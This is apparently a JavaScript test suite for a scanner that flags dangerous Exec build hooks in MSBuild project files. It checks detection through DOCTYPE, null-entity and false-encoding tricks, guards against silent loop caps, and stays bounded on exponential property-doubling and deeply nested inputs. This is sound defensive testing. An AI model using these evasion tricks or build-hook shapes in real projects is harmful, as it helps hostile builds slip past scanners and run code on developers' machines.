test('L3: a DOCTYPE, &#0; and a UTF-8 file declaring utf-16 are read the way MSBuild reads them, not reported as unreadable', async () => {
  for (const text of [
    `<!DOCTYPE Project [ <!ENTITY e "x"> ]><Project><Target Name="T" BeforeTargets="Build"><Exec Command="${ENC}" /></Target></Project>`,
    `<Project><PropertyGroup><A>&#0;</A></PropertyGroup><Target Name="T" BeforeTargets="Build"><Exec Command="${ENC}" /></Target></Project>`,
    `<?xml version="1.0" encoding="utf-16"?><Project><Target Name="T" BeforeTargets="Build"><Exec Command="${ENC}" /></Target></Project>`,
  ]) {
    const a = analyzeMsbuild(text)
    assert.deepEqual(a.gaps, [], text.slice(0, 40))
    assert.ok(a.dangerous, text.slice(0, 40))
  }
})

// --- the design rule, mechanically ---------------------------------------------------------------------------

test('dotnet.js has no silent caps: every fixed-size loop or list cut is next to the gap it reports, or says why it is bounded', async () => {
  const text = await readFile(new URL('../sandbox/scanner/checks/dotnet.js', import.meta.url), 'utf8')
  const lines = text.split('\n')
  const CAP = [
    /\bfor\s*\(\s*let\s+\w+\s*=\s*0\s*;\s*\w+\s*<\s*(\d{2,}|[A-Z_]{3,})\s*;/, // for (let i = 0; i < 12; ...)
    /\bwhile\s*\([^)]*\.(size|length)\s*<\s*(\d{2,}|[A-Z_]{3,})\b/, // while (seen.size < 32)
    /\.slice\(\s*0\s*,\s*(\d+|[A-Z_]{3,})\s*\)\s*\.(flatMap|map|forEach|filter|some|every)\(/, // list.slice(0, 1000).map(
    /\bfor\s*\(\s*const\s+\w+\s+of\s+[\w.]+\.slice\(\s*0\s*,\s*(\d+|[A-Z_]{3,})\s*\)/, // for (const x of list.slice(0, 100))
  ]
  const bad = []
  lines.forEach((l, i) => {
    if (/^\s*(\/\/|\*)/.test(l) || !CAP.some(re => re.test(l))) return
    const near = lines.slice(Math.max(0, i - 3), i + 4).join('\n')
    if (!/gaps?\.push|gap\(|\/\/ bounded:|opaque|approx/.test(near)) bad.push(`${i + 1}: ${l.trim()}`)
  })
  assert.deepEqual(bad, [])
})

test('the new evaluation stays bounded: a property doubling itself 3,000 times and 100,000 nested functions', () => {
  const props = Array.from({ length: 3000 }, (_, i) => (i === 0 ? '<P0>abcdefgh</P0>' : `<P${i}>$(P${i - 1})$(P${i - 1})</P${i}>`)).join('')
  let t = Date.now()
  const doubling = analyzeMsbuild(`<Project><PropertyGroup>${props}</PropertyGroup><Target Name="T"><Exec Command="$(P2999)" /></Target></Project>`)
  assert.ok(Date.now() - t < 5000, `${Date.now() - t} ms`)
  assert.ok(doubling.gaps.length > 0, 'the spent budget is a coverage gap')
  let e = "'x'"
  for (let i = 0; i < 100000; i++) e = `$([System.String]::Concat(${e}, 'y'))`
  t = Date.now()
  const nested = analyzeMsbuild(`<Project><Target Name="T"><Exec Command="${e}" /></Target></Project>`)
  assert.ok(Date.now() - t < 5000, `${Date.now() - t} ms`)
  assert.ok(nested.gaps.length > 0)
})
